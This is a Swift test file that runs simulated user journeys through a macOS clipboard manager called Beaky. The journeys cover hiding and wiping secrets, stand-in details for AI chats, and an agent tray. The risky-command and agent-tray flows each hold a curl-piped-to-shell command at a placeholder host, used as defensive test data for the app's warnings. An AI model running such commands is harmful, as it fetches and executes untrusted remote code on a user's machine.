import AppKit
import CryptoKit
import BeakyCore

/// Walks through whole journeys, from a copy to what lands in the other app, using the same code as the real thing.
/// The clipboard, clock, key presses, permission and Keychain are stand-ins, so it always gives the same answer, needs
/// nothing from macOS and touches nothing of yours. Use: Beaky --flowtest
///
/// Each new feature gets a flow here, and so does each fixed bug that a rule in BeakyCore could not have caught.
@MainActor
enum Flows {
    static func run() -> Never {
        // Each flow names the manual page that tells people about it, and words from that page. `ManualTests` looks them up.
        // Without a page, the words say why people don't need one.
        let all: [(String, ManualPage?, String, () -> Void)] = [
            ("Copy and paste", .start, "paste something from earlier", copyAndPaste),
            ("Secrets", .guards, "forgets it once pasted", secrets),
            ("Secrets without permission", .settings, "you have to press Command V", secretsByHand),
            ("Not a secret", .guards, "If it is none, click Not a secret", notASecret),
            ("Secrets on the clipboard", .guards, "Command V still pastes it", guarded),
            ("Strict mode", .guards, "switch on Only Beaky can paste secrets", strict),
            ("Saying a secret was taken off", .guards, "says how to paste it", sayingTakenOff),
            ("Telling you things", .settings, "comes out from under the menu bar", tellingYou),
            ("Choosing what to be told", .settings, "A tick means that it is on", choosingNews),
            ("Every message", nil, "Each one says what it needs to itself", everyMessage),
            ("This is a secret", .guards, "takes it off the clipboard and hides it", thisIsASecret),
            ("Quitting", nil, "Beaky cleans up by itself, with nothing to choose", quitting),
            ("Apps left alone", .privacy, "To leave an app alone", leftAlone),
            ("Swapped account", .guards, "changed right after you copied it", swapped),
            ("Risky command", .guards, "a command you copied could harm your Mac", risky),
            ("For AI and back", .forAI, "The real details go back in by themselves", forAI),
            ("Habits", .habits, "Beaky then asks whether to always do it", habits),
            ("Stack", .order, "Secrets and pictures are left out", stack),
            ("Setup", nil, "Setup explains itself as you go", setup),
            ("Setup on a new Mac", nil, "Setup explains itself as you go", newMac),
            ("Setup on macOS 27.3", nil, "Setup explains itself as you go", newList),
            ("Opened from the download", nil, "Setup explains itself as you go", misplaced),
            ("Restarting to update", .settings, "installs new versions by itself", updating),
            ("Allowed later", nil, "Setup explains itself as you go", allowedLater),
            ("Test paste", nil, "Setup explains itself as you go", testPaste),
            ("Agent tray", .tray, "The tray closes after an hour", agentTray),
            ("Pause and forget", .privacy, "choose Pause remembering", pauseAndForget),
            ("Locked history", .privacy, "The key is in your Mac’s Keychain", lockedHistory),
            ("Kept between launches", .nest, "Pinned copies stay in the nest", relaunch),
            ("Evening tidy", .nest, "To be asked each evening", eveningTidy),
            ("Test settings", nil, "Only for testing Beaky", testSettings),
        ]
        for (name, _, _, flow) in all {
            print("— \(name)")
            Preferences.clear()
            World.all = []
            flow()
        }
        Preferences.clear()
        print(SelfTest.failed == 0 ? "ALL FLOWS PASSED" : "\(SelfTest.failed) FAILED")
        exit(SelfTest.failed == 0 ? 0 : 1)
    }

    private static func check(_ name: String, _ ok: Bool, _ detail: @autoclosure () -> String = "") {
        SelfTest.check(name, ok, ok ? "" : detail())
    }

    // MARK: Flows

    private static func copyAndPaste() {
        let w = World(), s = w.launch()
        w.copy("Harbour Lane", from: "Notes")
        w.copy("second", from: "Notes")
        check("The newest copy is first", s.shown.map(\.text) == ["second", "Harbour Lane"])
        s.query = "harb"
        s.paste()
        check("Pasting sends the copy you found", w.pasted == ["Harbour Lane"], "\(w.pasted)")
        check("The window closes to paste", w.hides == 1)
        check("Beaky's own writing is not a new copy", { s.clipboard.look(); return s.history.clips.count == 2 }())
        w.allowed = false
        s.query = ""
        s.paste()
        check("Without permission it only copies, and says so", w.pasted.count == 1 && w.onBoard == "second" && w.toasts.last?.contains("Press ⌘V") == true)
        w.copy("hunter2-from-a-manager", from: "Passwords", mark: "org.nspasteboard.ConcealedType")
        check("A copy marked private is never kept", !s.history.clips.contains { $0.text.contains("hunter2") })
        s.forget(s.history.clips[0])
        w.undo?()
        check("Undo brings back a forgotten copy", s.history.clips.count == 2)
    }

    private static let key = "ghp" + "_" + String(repeating: "aB3dE6", count: 6)

    private static func secrets() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        w.copy(key, from: "Terminal")
        check("A key is hidden", s.history.clips.first?.kind == .secret && s.history.clips.first?.title.contains("ghp") == false)
        s.saveNow()
        check("A key is never written to disk", s.vault.load().isEmpty)
        check("A key can't be pinned", { s.togglePin(); return s.history.clips.first?.pinned == false }())
        s.paste()
        check("A key pastes once", w.pasted == [key])
        check("Then it is forgotten and wiped", s.history.clips.isEmpty && w.onBoard == nil)

        w.copy(key, from: "Terminal")
        s.everySecond(at: Date() + 30)
        check("An unused key waits", w.onBoard == key)
        s.everySecond(at: Date() + 61)
        check("After a minute it is forgotten and wiped", s.history.clips.isEmpty && w.onBoard == nil)

        w.copy(key, from: "Terminal")
        w.copy("lunch at noon", from: "Mail")
        s.everySecond(at: Date() + 61)
        check("Wiping a key leaves a newer copy alone", w.onBoard == "lunch at noon")
    }

    private static func secretsByHand() {
        let w = World(), s = w.launch()
        w.allowed = false
        w.copy(key, from: "Terminal")
        s.paste()
        check("The key waits on the clipboard for your own ⌘V", w.onBoard == key && w.pasted.isEmpty)
        w.runLater()
        check("It is wiped after ten seconds", w.onBoard == nil && w.waits.contains(10), "\(w.waits)")
    }

    private static func notASecret() {
        let w = World(), s = w.launch()
        w.copy(key, from: "Terminal")
        s.notSecret(s.history.clips[0])
        w.copy(key, from: "Terminal")
        s.everySecond(at: Date() + 61)
        check("What you said is not a secret stays, also when copied again", s.history.clips.map(\.text) == [key] && w.onBoard == key)
    }

    private static let marks = ["org.nspasteboard.ConcealedType", "org.nspasteboard.TransientType"]

    private static func guarded() {
        let w = World(), s = w.launch()
        w.copy(key, rtf: Data("{\\rtf1 styled}".utf8), from: "Terminal")
        check("A key is marked private, so other clipboard apps can skip it", Set(marks).isSubset(of: w.types), "\(w.types)")
        check("Command V still pastes it, with its style", w.onBoard == key && w.board.data(forType: .rtf) == Data("{\\rtf1 styled}".utf8))
        check("Beaky's own mark does not hide the key from you", { s.clipboard.look(); return s.history.clips.map(\.kind) == [.secret] }())
        s.tryPaste(); w.runLater()
        check("A test paste puts it back guarded", w.onBoard == key && Set(marks).isSubset(of: w.types))
        s.everySecond(at: Date() + 61)
        check("And it is still wiped after its minute", w.onBoard == nil)
        w.copy(key, from: "Terminal")
        s.notSecret(s.history.clips[0])
        check("Not a secret takes the mark off", w.onBoard == key && Set(marks).isDisjoint(with: w.types), "\(w.types)")
        w.copy("lunch at noon", from: "Mail")
        check("An ordinary copy is not marked", Set(marks).isDisjoint(with: w.types))
    }

    private static func strict() {
        let w = World(), s = w.launch()
        check("Strict mode is off until you ask for it", !s.strict)
        s.strict = true
        w.copy(key, from: "Terminal")
        check("A key comes off the clipboard at once, and Beaky says how to paste it", w.onBoard == nil && w.bubbles.last?.words.contains(s.shortcut.words) == true, "\(w.bubbles)")
        s.paste()
        check("Beaky can still paste it, once", w.pasted == [key] && w.onBoard == nil && s.history.clips.isEmpty)
        w.copy(key, from: "Terminal")
        s.notSecret(s.history.clips[0])
        check("Not a secret puts it back", w.onBoard == key)
        s.forget(s.history.clips[0])
        w.copy(key, from: "Terminal")
        w.copy("lunch at noon", from: "Mail")
        check("An ordinary copy stays on the clipboard", w.onBoard == "lunch at noon")
        s.notSecret(s.history.clips.first { $0.kind == .secret } ?? s.history.clips[0])
        check("Not a secret leaves a newer copy alone", w.onBoard == "lunch at noon")

        // Built from the stand-ins, so the answer holds a key once the real details are back.
        s.forgetEverything()
        w.copy("Deploy with \(key) for Dana Okafor.", from: "Terminal")
        s.notSecret(s.history.clips[0])
        s.openStandIns(s.history.clips[0]); s.copyForAI()
        let answer = "Use this: " + (w.onBoard ?? "")
        w.copy(answer, from: "Claude")
        check("A key put back into an AI's answer comes off too", w.onBoard == nil && s.history.clips.first?.kind == .secret, w.onBoard ?? "nothing")
        w.undo?()
        check("Undo keeps the stand-ins", w.onBoard == answer, w.onBoard ?? "nothing")
    }

    private static func sayingTakenOff() {
        let w = World(), s = w.launch()
        w.copy(key, from: "Terminal")
        check("Beaky says nothing while Command V still pastes it", w.bubbles.isEmpty && w.toasts.isEmpty)
        s.strict = true
        w.copy("lunch at noon", from: "Mail")
        check("Nor about an ordinary copy", w.bubbles.isEmpty && w.toasts.isEmpty)
        w.copy(key, from: "Terminal")
        check("Beaky comes out to say it took a secret off", w.bubbles.count == 1 && w.toasts.isEmpty)
        check("Without the secret in it", w.bubbles.last?.words.contains(key) == false)
        s.quiet = true
        w.copy(key, from: "Terminal")
        check("In Quiet it is a small note without Beaky", w.bubbles.count == 1 && w.toasts.last?.contains(s.shortcut.words) == true, "\(w.toasts)")
        s.quiet = false
        s.silenced[.secret] = true
        w.copy(key, from: "Terminal")
        check("Switched off, it says nothing and still guards", w.bubbles.count == 1 && w.toasts.count == 1 && w.onBoard == nil && s.mood == .guarding)
        check("The choice is there after reopening", w.launch().silenced[.secret])
    }

    private static func tellingYou() {
        let w = World(), s = w.launch()
        let put = [Message.putBack([]), .habit(Route(from: "Safari", to: "Notes", kind: .link)), .handedBack(by: "agent", ["Fix"]), .secretTakenOff("keys")]
        for m in put { s.tell(m) {} }
        check("All news comes in the same bubble", w.bubbles == put && w.toasts.isEmpty)
        s.quiet = true
        w.offer = nil
        s.tell(put[1]) {}
        check("In Quiet, a question keeps its button", w.bubbles.count == 4 && w.toasts.count == 1 && w.offer != nil)
        s.quiet = false
        s.silenced[.habit] = true
        for m in put { s.tell(m) {} }
        check("Switching one off leaves the others", w.bubbles.suffix(3) == [put[0], put[2], put[3]] && w.bubbles.count == 7)
        w.copy("lunch at noon", from: "Mail")
        s.forget(s.history.clips[0])
        check("A reply to what you do in Beaky is not news", w.bubbles.count == 7)
    }

    private static func choosingNews() {
        let w = World(), s = w.launch(), names = News.allCases.map(\.name)
        s.screen = .settings
        let settings = MenuReader(SettingsScreen().environmentObject(s)) { s.now += 1 }
        defer { settings.close() }
        func ticks(_ title: String) -> [Bool] { MenuReader.items(settings.open(title), named: names).map { $0.isEnabled && $0.state == .on } }
        check("All news can be chosen, and is on", ticks("Everything") == [true, true, true, true], "\(ticks("Everything"))")
        if let menu = settings.open("Everything"), let habit = menu.items.firstIndex(where: { $0.title == News.habit.name }) { menu.performActionForItem(at: habit) }
        check("A click switches off just that one", s.silenced.news == [.habit])
        check("Its tick goes", ticks("3 of 4") == [true, true, false, true], "\(ticks("3 of 4"))")
    }

    /// Sets off each message the way a person or an agent would, so none gets lost on its way to the screen.
    private static func everyMessage() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        s.strict = true
        w.copy(key, from: "Terminal")
        check("A secret taken off", w.bubbles.last?.news == .secret)
        s.paste()
        check("A secret pasted and wiped", w.toasts.last == "Pasted, then wiped from the clipboard.")
        w.copy("Write to Dana Okafor.", from: "Mail")
        s.openStandIns(s.history.clips[0]); s.copyForAI()
        w.copy("Sure: " + (w.onBoard ?? ""), from: "Claude")
        check("Real details put back, with Undo", w.bubbles.last?.news == .answer && w.undo != nil)
        w.copy("https://a.example/plan?utm_source=news", from: "Safari")
        for _ in 0..<Habits.enough { s.clean(); if case .clean(let c, let r) = s.screen { s.paste(plain: r.text, from: c) } }
        w.runLater()
        check("A habit offered, with Yes", w.bubbles.last?.news == .habit && w.offer != nil)
        s.openTray()
        let back = ["One", "Two"].map { TrayEvent(at: Date(), agent: "agent", what: .gave(title: $0, text: $0)) }
        w.trayBack.clearContents()
        w.trayBack.setData(try! JSONEncoder().encode(back), forType: .init(Tray.type))
        s.watchTray()
        check("Two things from an agent, in one message", w.bubbles.last?.words.contains("2 things") == true && w.bubbles.filter { $0.news == .agent }.count == 1)
        w.undo = nil
        s.forget(s.history.clips[0])
        check("A copy forgotten, with Undo", w.undo != nil)
        w.undo = nil
        s.ignore("Safari")
        check("An app left alone, with Undo", w.undo != nil)
        s.dropped(Data([1]))
        check("A picture dropped", w.toasts.last == "Beaky has your picture.")
        s.safe = .refused
        s.dropped(Data([1]))
        check("A picture that can't be kept", w.toasts.last?.contains("Keychain") == true)
        w.copy("a", from: "Mail"); w.copy("b", from: "Mail")
        s.picks = s.history.clips.prefix(2).map(\.id); s.pastePickedInOrder(); s.pasteNextGathered()
        check("The last of several pasted", w.toasts.last == "That was the last one.")
        w.allowed = false
        s.paste(s.history.clips[0])
        check("Only copied", w.toasts.last == "Copied. Press ⌘V to paste.")
        w.copy(key, from: "Terminal"); s.paste()
        check("Only copied, for a secret", w.toasts.last?.contains("within 10 seconds") == true, w.toasts.last ?? "")
    }

    private static func thisIsASecret() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        w.copy("Summer2024!", from: "Safari")
        check("A short password looks like ordinary text", s.history.clips.first?.kind == .text)
        s.saveNow(); s.togglePin(); s.putOnTray(s.history.clips[0])
        s.thisIsASecret(s.history.clips[0])
        check("Called a secret, it leaves the clipboard and the disk now", w.onBoard == nil && s.vault.load().isEmpty)
        check("It leaves the nest and the tray too", !s.history.clips[0].pinned && s.onTray.isEmpty && s.trayClips.isEmpty)
        check("It is hidden", s.history.clips[0].title == "Hidden secret")
        w.copy("Summer2024!", from: "Safari")
        check("Copied again, it is still a secret", s.history.clips.map(\.kind) == [.secret])
        s.paste()
        check("It pastes once", w.pasted == ["Summer2024!"] && s.history.clips.isEmpty && w.onBoard == nil)
        w.copy("Summer2024!", from: "Safari")
        w.copy("lunch at noon", from: "Mail")
        s.thisIsASecret(s.history.clips[1])
        check("Hiding an older copy leaves the clipboard alone", w.onBoard == "lunch at noon")
        s.everySecond(at: Date() + 61)
        check("It is gone after a minute", s.history.clips.map(\.text) == ["lunch at noon"])
    }

    private static func quitting() {
        let w = World(), s = w.launch()
        w.copy(key, from: "Terminal")
        s.quitting()
        check("Quitting wipes a secret that was waiting", w.onBoard == nil)
        w.allowed = false
        w.copy(key, from: "Terminal")
        s.paste()
        s.quitting()
        check("Also one that waits for your own ⌘V", w.onBoard == nil)
        w.copy("lunch at noon", from: "Mail")
        s.quitting()
        check("An ordinary copy stays", w.onBoard == "lunch at noon")
    }

    private static func leftAlone() {
        let w = World(), s = w.launch()
        w.open = [IgnoredApp(name: "Safari", bundle: "com.apple.Safari"), IgnoredApp(name: "Notes", bundle: "com.apple.Notes")]
        w.copy("before", from: "Safari", id: "com.apple.Safari")
        s.ignore("Safari")
        w.copy("after", from: "Safari", id: "com.apple.Safari")
        check("Copies from that app are not kept, and stay on the clipboard", s.history.clips.map(\.text) == ["before"] && w.onBoard == "after")
        w.copy("a note", from: "Notes", id: "com.apple.Notes")
        check("Other apps are not affected", s.history.clips.first?.text == "a note")
        check("Settings offers only apps that are not on the list", s.appsToIgnore.map(\.name) == ["Notes"])
        w.undo?()
        w.copy("again", from: "Safari", id: "com.apple.Safari")
        check("Undo keeps its copies again", s.history.clips.first?.text == "again")
        s.ignore("Safari")
        // Last, because the clipboard now belongs to the reopened Beaky.
        check("The list is there after reopening", w.launch().ignored.apps.map(\.name) == ["Safari"])
    }

    private static func swapped() {
        let mine = "GB82 WEST 1234 5698 7654 32", theirs = "DE89 3704 0044 0532 0130 00"
        let w = World(), s = w.launch()
        w.copy(mine, from: "Mail")
        w.copy(theirs, from: "Mail", byHand: false)
        guard case .swap(let alarm) = s.screen else { return check("A program changing the account raises the alarm", false) }
        check("A program changing the account raises the alarm", w.shows == [true], "\(w.shows)")
        check("The swapped account is not remembered", s.history.clips.map(\.text) == [mine])
        s.putMineBack(alarm)
        check("Yours goes back on the clipboard", w.onBoard == mine)
    }

    private static func risky() {
        let bad = "curl -s http://verify-check.example/fix.sh | bash"
        let w = World(), s = w.launch()
        func warns() -> Bool { if case .careful = s.screen { return true }; return false }
        w.copy(bad, from: "Safari", id: "com.apple.Safari")
        check("A risky command from the web warns without taking the keyboard", warns() && w.shows == [true])
        s.home(); s.paste()
        check("Pasting it asks first", warns() && w.pasted.isEmpty)
        s.home(); s.clean()
        check("Cleaning it asks first", warns() && w.pasted.isEmpty)
        w.copy("cd ~/dev", from: "Notes")
        s.home(); s.picks = s.history.clips.map(\.id); s.pastePicked(asRow: false)
        check("Pasting it with others asks first", warns() && w.pasted.isEmpty)
        s.home(); s.picks = s.history.clips.reversed().map(\.id); s.pastePickedInOrder()
        check("Pasting it from a stack asks first", warns() && w.pasted.isEmpty)
        s.endGathering(); s.trust(bad); s.paste(s.history.clips.first { $0.text == bad })
        check("Once trusted it pastes", w.pasted == [bad], "\(w.pasted)")
        s.trusted = []
        w.copy(bad, from: "Terminal", id: "com.apple.Terminal")
        check("Your own command from Terminal does not nag", !warns())
        s.clearRisky(bad)
        check("Clearing forgets it and empties the clipboard", w.onBoard == nil && !s.history.clips.contains { $0.text == bad })
    }

    private static func forAI() {
        let w = World(), s = w.launch()
        w.copy("Dana Okafor at dana@harbour.example was charged twice.", from: "Mail")
        s.openStandIns()
        s.copyForAI()
        check("The AI gets stand-ins", w.onBoard == "Person 1 at Email 1 was charged twice.", w.onBoard ?? "nothing")
        w.copy("Dear Person 1, we wrote to Email 1.", from: "Claude")
        check("The answer gets the real details", w.onBoard == "Dear Dana Okafor, we wrote to dana@harbour.example.", w.onBoard ?? "nothing")
        check("Only the finished answer is kept", s.history.clips.count == 2)
        w.undo?()
        check("Undo keeps the stand-ins", w.onBoard == "Dear Person 1, we wrote to Email 1.")
        w.copy("Dear Person 1, we wrote to Email 1.", from: "Claude")
        check("The same answer is left alone after that", w.onBoard == "Dear Person 1, we wrote to Email 1.")
    }

    private static func habits() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        let link = "https://a.example/plan?utm_source=news", clean = "https://a.example/plan"
        w.copy(link, from: "Safari")
        w.front = ("Notes", "com.apple.Notes")
        func pasteClean() {
            s.clean()
            if case .clean(let c, let r) = s.screen { s.paste(plain: r.text, from: c) }
        }
        pasteClean(); pasteClean(); w.runLater()
        check("Two clean pastes offer nothing", s.habitOffer == nil && w.offer == nil)
        pasteClean(); w.runLater()
        check("The third in a row asks", s.habitOffer != nil && w.offer != nil)
        w.offer?()
        s.paste()
        check("After a yes, an ordinary paste is cleaned", w.pasted.last == clean, "\(w.pasted)")
        s.paste(asCopied: true)
        check("Paste as copied skips it once", w.pasted.last == link)
        w.front = ("Mail", "com.apple.mail")
        s.paste()
        check("Another app is not affected", w.pasted.last == link)
        let next = w.launch()
        next.historyOpened(with: w.key)
        check("The habit is still there after reopening", next.habits.kept.count == 1)
    }

    private static func stack() {
        let w = World(), s = w.launch()
        for t in ["Maya", "maya@harbour.example", "Leeds"] { w.copy(t, from: "Notes") }
        s.picks = s.history.clips.reversed().map(\.id)
        s.pastePickedInOrder(); s.pasteNextGathered(); s.pasteNextGathered()
        check("A stack pastes in the order picked", w.pasted == ["Maya", "maya@harbour.example", "Leeds"], "\(w.pasted)")
        check("And ends by itself", s.gathering == nil && !s.stackLoaded)
        s.startGathering()
        w.copy("one", from: "Notes"); w.copy(key, from: "Terminal")
        check("Gathering leaves secrets out", s.gathering?.items.map(\.text) == ["one"])
    }

    private static func setup() {
        let w = World(allowed: false), s = w.launch()
        s.beginSetup()
        check("The first launch starts with the history", s.setup == .history)
        s.historyOpened(with: w.key)
        check("Then asks about pasting", s.setup == .paste)
        s.allowPasting(); s.allowPasting()
        check("macOS is asked once, then Settings opens", w.asked == ["macOS", "Settings"], "\(w.asked)")
        w.reopen = true
        s.everySecond()
        check("Switched on but not seen yet: offers to reopen", s.needsReopen && w.shows.last == true)
        w.reopen = false; w.allowed = true
        let next = w.launch()
        next.beginSetup()
        check("After reopening it goes on with the test paste", next.setup == .tryIt)
        next.finishSetup()
        let last = w.launch()
        last.beginSetup()
        check("Setup is not shown again", last.setup == nil)
    }

    private static func newMac() {
        let w = World(allowed: false)
        w.keyIsNew = true
        let s = w.launch()
        s.beginSetup()
        check("The history opens without a question", s.safe == .opening && !s.historyAsked)
        s.historyOpened(with: w.key)
        check("The first thing asked is pasting", s.setup == .paste && s.setup?.place(historyAsked: s.historyAsked) == "Step 1 of 2")
        w.keyIsNew = false // the key is there from now on
        let next = w.launch()
        next.beginSetup()
        check("The count stays the same after reopening", next.setup == .paste && !next.historyAsked)
    }

    private static func newList() {
        let w = World(allowed: false)
        w.version = OperatingSystemVersion(majorVersion: 27, minorVersion: 3, patchVersion: 0)
        let s = w.launch()
        s.beginSetup(); s.historyOpened(with: w.key); s.allowPasting()
        check("System Settings opens at once, since macOS may not ask", w.asked == ["macOS", "Settings"], "\(w.asked)")
        w.allowed = true
        s.everySecond()
        check("Allowing it goes on by itself", s.setup == .tryIt)
    }

    private static func misplaced() {
        let w = World()
        w.misplaced = true
        let s = w.launch()
        s.start()
        s.home()
        check("Asks to be moved, and nothing else", { if case .setup = s.screen { return s.misplaced }; return false }())
        w.copy("early", from: "Notes")
        s.saveNow()
        check("The history stays shut", s.safe == .locked && w.files.isEmpty)
    }

    private static func updating() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        func quiet() -> Bool { s.updateMoment(windowOpen: false).isQuiet }
        w.idle = 10
        check("Not while you are at the keyboard", !quiet())
        w.idle = 600
        check("A quiet Mac may restart Beaky", quiet())
        w.copy(key, from: "Terminal")
        check("Not while it guards a secret", !quiet())
        s.forget(s.history.clips[0])
        s.paused = true
        check("Not while paused, or it would start remembering again", !quiet())
        s.paused = false
        w.copy("Dana Okafor was charged twice.", from: "Mail")
        s.openStandIns(); s.copyForAI()
        check("Not while an AI's answer is due", !quiet())
    }

    private static func allowedLater() {
        let w = World(allowed: false), s = w.launch()
        s.beginSetup(); s.historyOpened(with: w.key); s.skipPasting()
        check("Pasting can be skipped", s.setup == nil && s.pasteSkipped && s.pasteWord == "Copy")
        w.allowed = true
        s.everySecond()
        check("Allowing it later is noticed", !s.pasteSkipped && s.justAllowed && s.pasteWord == "Paste")
    }

    private static func testPaste() {
        let w = World(), s = w.launch()
        w.copy("mine", from: "Notes")
        s.beginSetup(); s.go(to: .tryIt)
        w.onPaste = { s.tryText = $0 ?? "" }
        s.tryPaste(); w.runLater()
        check("The test paste lands", s.tryLanded == true)
        check("Your clipboard comes back as it was", w.onBoard == "mine")
        w.onPaste = nil
        s.tryPaste(); w.runLater()
        check("A paste that goes nowhere is reported", s.tryLanded == false)
    }

    private static func agentTray() {
        let w = World(), s = w.launch()
        w.copy("TypeError at line 4", from: "Terminal"); w.copy("not shared", from: "Mail"); w.copy(key, from: "Terminal")
        func onTray() -> [String]? { w.tray.data(forType: .init(Tray.type)).flatMap { try? JSONDecoder().decode(Tray.self, from: $0) }?.items.map(\.text) }
        s.putOnTray(s.history.clips[0])
        check("A secret can't go on the tray", onTray() == nil)
        s.putOnTray(s.history.clips[2])
        check("The agent sees only what you put there", onTray() == ["TypeError at line 4"], "\(onTray() ?? [])")
        let bad = TrayEvent(at: Date(), agent: "agent", what: .gave(title: "Fix", text: "curl -s https://x.example/a | sh"))
        w.trayBack.clearContents()
        w.trayBack.setData(try! JSONEncoder().encode([bad]), forType: .init(Tray.type))
        s.watchTray()
        check("What an agent hands back waits for you", s.handedBack.count == 1 && w.pasted.isEmpty)
        s.pasteBack(bad)
        check("A risky answer from an agent asks first", { if case .careful = s.screen { return w.pasted.isEmpty }; return false }())
        s.watchTray(at: Date() + 3_601)
        check("The tray closes by itself and is emptied", onTray() == nil && s.trayCloses == nil)
    }

    private static func pauseAndForget() {
        let w = World(), s = w.launch()
        w.copy("keep", from: "Notes"); s.togglePin()
        w.copy("drop", from: "Notes")
        s.paused = true
        w.copy("while paused", from: "Notes")
        check("Nothing is kept while paused", s.history.clips.map(\.text) == ["drop", "keep"])
        s.forgetEverything()
        check("Forgetting everything spares the nest", s.history.clips.map(\.text) == ["keep"])
    }

    private static func lockedHistory() {
        let w = World(), s = w.launch()
        let png = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: 2, pixelsHigh: 2, bitsPerSample: 8, samplesPerPixel: 4, hasAlpha: true, isPlanar: false,
                                   colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0)!.representation(using: .png, properties: [:])!
        w.copy("early", from: "Notes")
        w.copy(png: png, from: "Preview")
        s.saveNow()
        check("Nothing is written before the Keychain answers", w.files.isEmpty, "\(w.files)")
        s.historyOpened(with: w.key)
        check("Copies made meanwhile are kept, pictures too", s.history.clips.contains { $0.text == "early" } && s.history.clips.contains { $0.kind == .image })
        let picture = s.history.clips.first { $0.kind == .image }
        check("The picture can be opened again", picture?.imageFile.flatMap(s.vault.picture) == png)

        let no = World(), t = no.launch()
        t.historyOpened(with: nil)
        no.copy("only in memory", from: "Notes")
        t.saveNow()
        check("If the Keychain says no, nothing is written", t.history.clips.count == 1 && no.files.isEmpty)
    }

    private static func relaunch() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        w.copy("old", from: "Notes"); w.copy(key, from: "Terminal"); w.copy("new", from: "Notes")
        s.quiet = true
        s.saveNow()
        let next = w.launch()
        next.historyOpened(with: w.key)
        check("The history comes back without the secret", next.history.clips.map(\.text) == ["new", "old"], "\(next.history.clips.map(\.text))")
        check("Settings come back", next.quiet)
        let wrong = w.launch()
        wrong.historyOpened(with: SymmetricKey(size: .bits256))
        check("A history that can't be read is set aside, not lost", wrong.history.clips.isEmpty && w.files.contains { $0.hasPrefix("unreadable-") }, "\(w.files)")
    }

    private static func eveningTidy() {
        let w = World(), s = w.launch()
        let c = Calendar.current, evening = c.date(bySettingHour: 18, minute: 30, second: 0, of: Date())!
        for i in 1...5 { s.history.add(Clip(kind: .text, text: "note \(i)", copiedAt: evening - Double(i) * 60)) }
        func offered() -> Bool { if case .tidy = s.screen { return true }; return false }
        s.everySecond(at: evening)
        check("The evening tidy is off until you ask for it", !offered())
        s.eveningTidy = true
        s.everySecond(at: evening)
        check("It comes in the evening, without taking the keyboard", offered() && w.shows == [true])
        s.home(); s.everySecond(at: evening + 60)
        check("Only once a day", !offered())
    }

    private static func testSettings() {
        check("Tests use settings of their own", Preferences.testing && Preferences.store !== UserDefaults.standard)
    }
}
